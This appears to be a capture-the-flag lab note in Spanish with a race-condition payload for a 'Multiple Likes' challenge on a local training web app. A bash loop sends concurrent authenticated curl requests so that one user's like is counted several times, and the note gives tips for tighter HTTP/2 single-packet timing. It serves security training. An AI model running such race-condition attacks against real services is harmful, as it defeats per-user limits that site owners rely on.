# Payloads — race-condition

```bash
BASE=http://localhost:3000
# R = _id de una reseña sin like de A
for i in 1 2 3; do
  curl -s -o /dev/null -w '%{http_code}\n' "$BASE/rest/products/reviews" \
    -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
    -d "$(jq -n --arg r "$R" '{id:$r}')" &
done; wait
curl -s "$BASE/rest/products/1/reviews" | jq --arg r "$R" '.data[]|select(._id==$r)|{likesCount,likedBy}'
```
**Éxito:** `likesCount` ≥ 2 y el email de A repetido. Reto "Multiple Likes": 3.

Para ventanas más estrechas: HTTP/2 single-packet desde Repeater/Replay en grupo.
